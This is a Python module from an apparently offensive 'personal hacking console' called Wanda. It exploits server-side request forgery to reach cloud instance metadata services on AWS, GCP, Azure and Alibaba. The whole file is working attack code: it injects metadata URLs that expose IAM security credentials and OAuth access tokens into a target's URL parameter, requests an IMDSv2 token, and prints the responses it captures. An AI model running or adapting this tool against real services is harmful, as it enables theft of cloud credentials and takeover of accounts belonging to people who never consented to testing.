# Wanda — personal hacking console
# Created by Saintpeters11 (@Saintp304)
# github.com/saintp304/wanda  ·  © 2026
# MIT license — keep this credit in all copies or derivatives

# modules/infra_cloud_meta.py — NEW FILE. Cloud metadata exploitation (IMDS, GCP, Azure).
import urllib.request
import urllib.error
import json
import re
import socket
import time
from core.colors import C, module, info, found, warn, err, success, divider
from core.http import get_client

MODULE_INFO = {
    "name": "infra_cloud_meta",
    "category": "web",
    "description": "Cloud metadata exploit — IMDS v1/v2, GCP, Azure, Alibaba",
    "short_desc": "Cloud metadata SSRF",
    "author": "Saintpeters11 (@Saintp304)",
}
OPTIONS = {
    "TARGET": None,          # URL with a URL-fetching param or direct target
    "PARAM": "",             # optional param name (auto-detect)
    "SOURCE": "all",         # all | aws | gcp | azure | alibaba
}
REQUIRED = ["TARGET"]

# cloud metadata endpoints by provider
METADATA = {
    "aws": [
        ("AWS IMDSv1 — credentials", "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
         "instance-id"),
        ("AWS IMDSv1 — user-data", "http://169.254.169.254/latest/user-data/", "ami-id"),
        ("AWS IMDSv1 — instance-id", "http://169.254.169.254/latest/meta-data/instance-id", "i-"),
        ("AWS IMDSv1 — hostname", "http://169.254.169.254/latest/meta-data/hostname", "ec2"),
        ("AWS IMDSv1 — account-id", "http://169.254.169.254/latest/meta-data/ami-id", "ami-"),
    ],
    "gcp": [
        ("GCP — token", "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token",
         "access_token"),
        ("GCP — project", "http://metadata.google.internal/computeMetadata/v1/project/project-id", "project"),
        ("GCP — instance", "http://metadata.google.internal/computeMetadata/v1/instance/name", "instance"),
    ],
    "azure": [
        ("Azure — token", "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/",
         "access_token"),
        ("Azure — instance", "http://169.254.169.254/metadata/instance?api-version=2017-08-01", "vmId"),
    ],
    "alibaba": [
        ("Alibaba — metadata", "http://100.100.100.200/latest/meta-data/", "instance-id"),
        ("Alibaba — RAM token", "http://100.100.100.200/latest/meta-data/ram/security-credentials/",
         "AccessKeyId"),
    ],
}


def _test_direct(client, url, expected, timeout=10):
    """Direct fetch — no SSRF, just test if cloud metadata is reachable."""
    headers = {"Metadata-Flavor": "Google"} if "google" in url else {}
    r = client.get(url, headers=headers, timeout=timeout)
    if not r.ok:
        return None
    if expected and expected in (r.body or ""):
        return r.body[:200]
    return None


def _test_ssrf_param(client, target, param, payload_url, expected, timeout=10):
    """Send metadata URL through target's SSRF param."""
    import urllib.parse
    parsed = urllib.parse.urlparse(target)
    qs = {k: (v[0] if v else "") for k, v in urllib.parse.parse_qs(parsed.query, keep_blank_values=True).items()}
    if param and param not in qs:
        qs[param] = payload_url
        test_url = urllib.parse.urlunparse(parsed._replace(query=urllib.parse.urlencode(qs)))
    else:
        qs[param] = payload_url
        base = urllib.parse.urlunparse(parsed._replace(query=""))
        test_url = base + "?" + urllib.parse.urlencode(qs)

    headers = {"Metadata-Flavor": "Google"} if "google" in payload_url else {}
    r = client.get(test_url, headers=headers, timeout=timeout)
    if not r.ok:
        return None
    if expected and expected in (r.body or ""):
        return r.body[:200]
    return None


def _detect_aws_imdsv2(client, target, param, timeout=10):
    """Test AWS IMDSv2 — requires PUT for token first."""
    try:
        # IMDSv2 requires PUT to /latest/api/token
        token_url = "http://169.254.169.254/latest/api/token"
        # try via SSRF if param, else direct
        if param:
            # use URL that triggers PUT — hard to do via param
            info("  IMDSv2 token requires PUT — testing direct")
        # direct PUT
        r = client.put(token_url, headers={"X-aws-ec2-metadata-token-ttl-seconds": "21600"})
        if r.ok and r.status == 200 and len(r.body) > 20:
            return {"token": r.body, "url": token_url}
    except Exception:
        pass
    return None


def run(options, findings=None):
    target = options["TARGET"].strip()
    param_opt = options.get("PARAM", "").strip()
    source = options.get("SOURCE", "all").lower()

    client = get_client(findings.workspace if findings else "default")
    module("CLOUD METADATA EXPLOIT")
    info(f"Target: {target}")
    if param_opt:
        info(f"Param: {param_opt}")

    # determine if target is itself a cloud instance (direct) or SSRF
    if not target.startswith("http"):
        target = "http://" + target

    # check which sources to test
    sources = []
    if source == "all":
        sources = list(METADATA.keys())
    elif source in METADATA:
        sources = [source]
    else:
        sources = ["aws"]  # default

    hits = 0
    for src in sources:
        divider()
        info(f"=== {src.upper()} metadata ===")
        for name, url, expected in METADATA[src]:
            info(f"  {name}")
            # try SSRF via param first
            if param_opt:
                body = _test_ssrf_param(client, target, param_opt, url, expected)
                if body:
                    found(f"SSRF CLOUD METADATA: {name}")
                    info(f"  response: {body[:200]}")
                    hits += 1
                    if findings:
                        findings.add_vuln({
                            "type": f"ssrf_{src}_metadata",
                            "url": target,
                            "param": param_opt,
                            "detail": f"{name}: {body[:120]}",
                        }, severity="CRITICAL")
                    continue
            # try direct
            body = _test_direct(client, url, expected)
            if body:
                found(f"DIRECT CLOUD METADATA: {name}")
                info(f"  response: {body[:200]}")
                hits += 1
                if findings:
                    findings.add_vuln({
                        "type": f"{src}_metadata_exposed",
                        "url": url,
                        "detail": f"{name}: {body[:200]}",
                    }, severity="CRITICAL")

    # AWS IMDSv2 test
    if "aws" in sources:
        divider()
        info("AWS IMDSv2 test")
        tok = _detect_aws_imdsv2(client, target, param_opt)
        if tok:
            found(f"AWS IMDSv2 token obtained")
            if findings:
                findings.add_vuln({
                    "type": "aws_imdsv2_token",
                    "url": tok["url"],
                    "detail": "IMDSv2 token obtained — cloud metadata accessible",
                }, severity="CRITICAL")

    divider()
    if hits:
        success(f"cloud metadata — {hits} finding(s)")
    else:
        info("cloud metadata — no access")
        info("note: target may not be in cloud, or SSRF blocked")
        info("     for SSRF: use web_ssrf_local with CLOUD_METADATA probes first")
